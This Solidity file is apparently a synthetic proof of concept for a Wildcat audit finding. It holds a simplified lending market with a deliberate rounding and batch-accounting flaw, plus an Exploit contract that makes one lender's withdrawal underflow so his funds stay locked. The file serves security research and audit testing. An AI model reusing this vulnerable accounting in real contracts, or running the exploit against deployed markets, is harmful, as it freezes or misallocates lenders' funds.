// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/* Wildcat — a closed market pays a batch before every lender has queued (Code4rena H-01, AuditVault 41701).
   SYNTHETIC, cheatcode-free. executeWithdrawal uses
   mulDiv(normalizedAmountPaid, scaledAmount, scaledTotalAmount) on the live batch.
   Alice withdraws at the pre-join rate. Bob's 1-wei queues round a scaled unit up while
   reserving only 1 wei, and Laurence's full withdrawal then underflows normalizedUnclaimedWithdrawals.
   His 3 ETH stays in the market. */

contract Cash {
    mapping(address => uint256) public balanceOf;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function transfer(address to, uint256 amount) external {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
    }
}

library MathUtils {
    function mulDiv(uint256 a, uint256 b, uint256 c) internal pure returns (uint256) {
        return a * b / c;
    }
}

contract Market {
    uint256 public constant RAY = 100;
    uint256 public scaleFactor = 300;
    Cash public asset;
    bool public closed;
    uint256 public normalizedAmountPaid;
    uint256 public scaledTotalAmount;
    uint256 public normalizedUnclaimedWithdrawals;
    mapping(address => uint256) public scaledBalance;
    mapping(address => uint256) public scaledQueued;
    mapping(address => uint256) public normalizedWithdrawn;

    constructor(Cash _asset) {
        asset = _asset;
    }

    function scaleAmount(uint256 amount) public view returns (uint256) {
        return (amount * RAY + scaleFactor - 1) / scaleFactor;
    }

    function normalize(uint256 scaled) public view returns (uint256) {
        return scaled * scaleFactor / RAY;
    }

    function deposit(address lender, uint256 scaled) external {
        scaledBalance[lender] += scaled;
    }

    function closeMarket() external {
        closed = true;
        // Wildcat b25e528: pendingWithdrawalExpiry = 0, so this batch can be
        // executed and later queueWithdrawal calls cannot join it.
        batchFrozen = true;
    }

    function queueWithdrawal(address lender, uint256 amount) external {
        uint256 scaled = scaleAmount(amount);
        require(scaled > 0, "zero");
        require(scaledBalance[lender] >= scaled, "balance");
        scaledBalance[lender] -= scaled;
        _queue(lender, scaled, amount);
    }

    function queueFullWithdrawal(address lender) external {
        uint256 scaled = scaledBalance[lender];
        require(scaled > 0, "zero");
        scaledBalance[lender] = 0;
        _queue(lender, scaled, normalize(scaled));
    }

    function _queue(address lender, uint256 scaled, uint256 normalized) internal {
        if (batchFrozen) return _queueFresh(lender, scaled, normalized);
        scaledQueued[lender] += scaled;
        normalizedAmountPaid += normalized;
        scaledTotalAmount += scaled;
        normalizedUnclaimedWithdrawals += normalized;
    }

    function executeWithdrawal(address lender) external returns (uint256) {
        require(closed, "open");
        // Batch 0 stopped accepting queues at close. A lender who queued only
        // after that is paid from the later batch, once it is no longer pending.
        if (scaledQueued[lender] == 0) return _payFresh(lender);
        uint128 newTotalWithdrawn = uint128(
            MathUtils.mulDiv(normalizedAmountPaid, scaledQueued[lender], scaledTotalAmount)
        ); // frozen at close: later queues no longer change this total
        uint256 owed = uint256(newTotalWithdrawn) - normalizedWithdrawn[lender];
        if (owed == 0) return _payFresh(lender);
        normalizedWithdrawn[lender] = newTotalWithdrawn;
        normalizedUnclaimedWithdrawals -= owed;
        asset.transfer(lender, owed);
        return owed;
    }

    // Appended. Post-close batches. A closed market uses duration 0, so the
    // batch expires when block.timestamp moves past the timestamp it opened at
    // (hasPendingExpiredBatch is expiry < block.timestamp). Until then it is
    // the pending batch and executeWithdrawal reverts, as in
    // `expiry == pendingWithdrawalExpiry`.
    bool internal batchFrozen;
    uint256 internal pendingId;
    uint256 internal nextId = 1;
    mapping(uint256 => uint256) internal batchPaid;
    mapping(uint256 => uint256) internal batchScaled;
    mapping(uint256 => uint256) internal batchUnclaimed;
    mapping(uint256 => uint256) internal batchExpiry;
    mapping(uint256 => mapping(address => uint256)) internal batchQueued;
    mapping(uint256 => mapping(address => uint256)) internal batchWithdrawn;
    mapping(address => uint256[]) internal lenderBatches;

    function _roll() internal {
        if (pendingId != 0 && batchExpiry[pendingId] < block.timestamp) pendingId = 0;
    }

    function _queueFresh(address lender, uint256 scaled, uint256 normalized) internal {
        _roll();
        if (pendingId == 0) {
            pendingId = nextId++;
            batchExpiry[pendingId] = block.timestamp;
        }
        uint256 n = lenderBatches[lender].length;
        if (n == 0 || lenderBatches[lender][n - 1] != pendingId) lenderBatches[lender].push(pendingId);
        batchQueued[pendingId][lender] += scaled;
        batchPaid[pendingId] += normalized;
        batchScaled[pendingId] += scaled;
        batchUnclaimed[pendingId] += normalized;
    }

    function _payFresh(address lender) internal returns (uint256) {
        _roll();
        uint256 n = lenderBatches[lender].length;
        for (uint256 i; i < n; i++) {
            uint256 id = lenderBatches[lender][i];
            if (id == pendingId || batchQueued[id][lender] == 0) continue;
            uint256 newTotal = MathUtils.mulDiv(batchPaid[id], batchQueued[id][lender], batchScaled[id]);
            if (newTotal == batchWithdrawn[id][lender]) continue;
            uint256 owed = newTotal - batchWithdrawn[id][lender];
            batchWithdrawn[id][lender] = newTotal;
            batchUnclaimed[id] -= owed;
            asset.transfer(lender, owed);
            return owed;
        }
        // The newest batch is still pending: Wildcat reverts WithdrawalBatchNotExpired.
        if (n != 0 && lenderBatches[lender][n - 1] == pendingId) revert("not expired");
        revert("zero owed");
    }
}

contract Exploit {
    Cash public token; // nonce 1
    Market public market; // nonce 2
    address public constant ALICE = address(uint160(0xA11CE));
    address public constant BOB = address(uint160(0xB0B));
    address public constant LAURENCE = address(uint160(0x1A0));
    bool public laurenceReverted;
    uint256 public aliceGot;
    uint256 public bobGot;
    uint256 public stuck;

    constructor() {
        token = new Cash();
        market = new Market(token);
    }

    function run() external {
        market.deposit(ALICE, 100 ether);
        market.deposit(BOB, 3);
        market.deposit(LAURENCE, 1 ether);
        token.mint(address(market), 300 ether + 3 ether + 5);

        market.queueFullWithdrawal(ALICE);
        market.closeMarket();
        aliceGot = market.executeWithdrawal(ALICE);

        market.queueWithdrawal(BOB, 1);
        market.queueWithdrawal(BOB, 1);
        market.queueFullWithdrawal(BOB);
        market.queueFullWithdrawal(LAURENCE);

        bobGot = market.executeWithdrawal(BOB);
        try market.executeWithdrawal(LAURENCE) {
            laurenceReverted = false;
        } catch {
            laurenceReverted = true;
        }

        stuck = token.balanceOf(address(market));
        require(aliceGot == 300 ether, "alice");
        require(bobGot == 8, "bob");
        require(laurenceReverted, "laurence paid");
        require(token.balanceOf(LAURENCE) == 0, "laurence received");
        require(market.scaledBalance(LAURENCE) == 0, "position not burned");
        require(stuck == 3 ether - 3, "stuck");
    }
}
